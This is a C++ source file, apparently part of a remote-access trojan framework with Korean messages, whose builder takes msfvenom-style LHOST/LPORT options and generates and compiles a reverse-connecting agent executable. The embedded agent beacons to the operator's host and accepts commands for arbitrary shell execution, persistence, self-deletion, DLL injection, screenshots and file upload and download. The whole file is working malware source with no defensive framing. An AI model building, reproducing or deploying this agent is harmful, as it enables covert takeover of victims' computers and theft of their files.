#include "builder.hpp"
#include <iostream>
#include <sstream>
#include <fstream>
#include <cstdlib>
#include <filesystem>

bool AgentBuilder::generate_agent_binary(const std::string& cmd_line) {
    std::istringstream iss(cmd_line);
    std::string token, payload, lhost, lport_str, format, output_filename;

    while (iss >> token) {
        if (token == "-p" && iss >> token) payload = token;
        else if (token.rfind("LHOST=", 0) == 0) lhost = token.substr(6);
        else if (token.rfind("LPORT=", 0) == 0) lport_str = token.substr(6);
        else if (token == "-f" && iss >> token) format = token;
        else if (token == ">" && iss >> token) output_filename = token;
    }

    if (lhost.empty() || lport_str.empty() || output_filename.empty()) {
        std::cout << "[!] 잘못된 빌드 옵션입니다. LHOST, LPORT, 출력파일명(>)을 확인하세요.\n";
        std::cout << "    사용법 : build -p cpp/reverse_tcp LHOST=127.0.0.1 LPORT=8080 -f exe > agent.exe\n";
        return false;
    }

    std::cout << "[*] 에이전트 소스 코드 컴파일 및 페이로드 빌드 시작...\n";
    std::cout << "    LHOST=" << lhost << ", LPORT=" << lport_str << " -> " << output_filename << "\n";
    std::filesystem::path build_dir = std::filesystem::path("build");
    std::error_code ec;
    std::filesystem::create_directories(build_dir, ec);
    std::string temp_cpp = (build_dir / "_tmp_agent_gen.cpp").string();
    std::ofstream out(temp_cpp);
    if (!out) {
        std::cout << "[!] 임시 빌드 소스 파일 생성 실패\n";
        return false;
    }
    out << "#define CONFIG_SERVER_IP \"" << lhost << "\"\n";
    out << "#define CONFIG_SERVER_PORT " << lport_str << "\n";
    out << R"(
#include "common/socket_common.h"
#include "agent/commands.hpp"
#include <thread>
#include <chrono>
#include <iostream>
#include <fstream>
#include <filesystem>
#include <atomic>
#include <cstring>
#include <cstdlib>

namespace {
bool write_file_bytes(const std::string& path, const std::string& data) {
    std::filesystem::path fs_path(path);
    if (fs_path.has_parent_path()) {
        std::error_code ec;
        std::filesystem::create_directories(fs_path.parent_path(), ec);
    }
    std::ofstream file(fs_path, std::ios::binary | std::ios::trunc);
    if (!file) return false;
    file.write(data.data(), static_cast<std::streamsize>(data.size()));
    return file.good();
}
std::string decode_transfer_payload(const std::string& payload, std::string& path, std::string& data) {
    if (payload.size() < sizeof(uint32_t)) return "[!] 파일 패킷 구문 오류";
    uint32_t path_len = 0;
    std::memcpy(&path_len, payload.data(), sizeof(path_len));
    size_t offset = sizeof(uint32_t);
    if (payload.size() < offset + path_len) return "[!] 파일 패킷 크기 오류";
    path = payload.substr(offset, path_len);
    data = payload.substr(offset + path_len);
    return "";
}
}

int main() {
    if (!init_networking()) return 1;

    std::string server_ip = CONFIG_SERVER_IP;
    int server_port = CONFIG_SERVER_PORT;
    SocketType sock = INVALID_SOCKET_VAL;
    sockaddr_in server_addr;
    std::memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(server_port);
    inet_pton(AF_INET, server_ip.c_str(), &server_addr.sin_addr);
    while (true) {
        sock = socket(AF_INET, SOCK_STREAM, 0);
        if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) != SOCKET_ERR_VAL) break;
        CLOSE_SOCKET(sock);
        std::this_thread::sleep_for(std::chrono::seconds(3));
    }
    std::string system_info = AgentCommands::collect_system_info();
    send_packet(sock, PacketType::SYSTEM_INFO, system_info);

    std::atomic<bool> keep_running{true};
    std::thread heartbeat_thread([&]() {
        while (keep_running) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            if (!keep_running) break;
            send_packet(sock, PacketType::HEARTBEAT, "ping");
        }
    });
    while (keep_running) {
        PacketHeader header;
        std::string payload;
        RecvStatus status = recv_packet(sock, &header, payload);
        if (status == RecvStatus::TIMEOUT) continue;
        if (status == RecvStatus::DISCONNECTED) break;

        switch (header.type) {
            case PacketType::SHELL_CMD: {
                std::string result;
                if (payload == "persist") {
                    result = AgentCommands::install_persistence();
                } else if (payload == "selfdelete") {
                    result = AgentCommands::self_delete();
                } else if (payload.rfind("injectdll ", 0) == 0) {
                    std::istringstream iss(payload);
                    std::string cmd, proc, dll;
                    iss >> cmd >> proc >> dll;
                    result = AgentCommands::inject_dll(proc, dll);
                } else {
                    result = AgentCommands::execute_shell(payload);
                }
                send_packet(sock, PacketType::SHELL_RESULT, result);
                break;
            }
            case PacketType::SCREENSHOT: {
                std::string img_data = AgentCommands::capture_screen();
                if (img_data.substr(0, 3) == "[!]") {
                    send_packet(sock, PacketType::SHELL_RESULT, img_data);
                } else {
                    std::string filename = "screenshot.png";
                    uint32_t path_len = static_cast<uint32_t>(filename.size());
                    std::string transfer_payload(sizeof(path_len), '\0');
                    std::memcpy(transfer_payload.data(), &path_len, sizeof(path_len));
                    transfer_payload += filename;
                    transfer_payload += img_data;
                    send_packet(sock, PacketType::FILE_DATA, transfer_payload);
                }
                break;
            }
            case PacketType::FILE_UPLOAD: {
                std::string path, data;
                std::string err = decode_transfer_payload(payload, path, data);
                if (err.empty()) {
                    bool ok = write_file_bytes(path, data);
                    send_packet(sock, PacketType::FILE_STATUS, ok ? "[+] 업로드 성공" : "[!] 업로드 실패");
                } else {
                    send_packet(sock, PacketType::FILE_STATUS, err);
                }
                break;
            }
            case PacketType::FILE_DOWNLOAD: {
                std::string path, data;
                std::string err = decode_transfer_payload(payload, path, data);
                if (err.empty()) {
                    std::ifstream in(path, std::ios::binary);
                    if (in) {
                        std::string bytes((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
                        uint32_t path_len = static_cast<uint32_t>(path.size());
                        std::string transfer_payload(sizeof(path_len), '\0');
                        std::memcpy(transfer_payload.data(), &path_len, sizeof(path_len));
                        transfer_payload += path;
                        transfer_payload += bytes;
                        send_packet(sock, PacketType::FILE_DATA, transfer_payload);
                    } else {
                        send_packet(sock, PacketType::FILE_STATUS, "[!] 파일이 존재하지 않음 : " + path);
                    }
                } else {
                    send_packet(sock, PacketType::FILE_STATUS, err);
                }
                break;
            }
            default: break;
        }
    }
    keep_running = false;
    if (heartbeat_thread.joinable()) heartbeat_thread.join();
    CLOSE_SOCKET(sock);
    cleanup_networking();
    return 0;
}
)";
    out.close();
    std::string output_path = output_filename;
    if (output_path.find('/') == std::string::npos && output_path.find('\\') == std::string::npos) {
        output_path = (build_dir / output_filename).string();
    }

    std::string build_cmd;
    if (format == "exe" || output_filename.find(".exe") != std::string::npos) {
        build_cmd = "x86_64-w64-mingw32-g++ -O2 -DNO_OPENSSL -I. -I.. " + temp_cpp + " agent/commands.cpp -o " + output_path + " -lws2_32 -static";
    } else {
        build_cmd = "g++ -O2 -I. -I.. " + temp_cpp + " agent/commands.cpp -o " + output_path + " -std=c++17";
    }

    int res = std::system(build_cmd.c_str());
    std::filesystem::remove(temp_cpp, ec);

    if (res == 0) {
        std::cout << "[+] 에이전트 바이너리가 성공적으로 생성되었습니다 : " << output_path << "\n";
        return true;
    } else {
        std::cout << "[!] 빌드 중 오류가 발생했습니다. 컴파일러 환경(g++ / mingw)을 확인하세요.\n";
        return false;
    }
}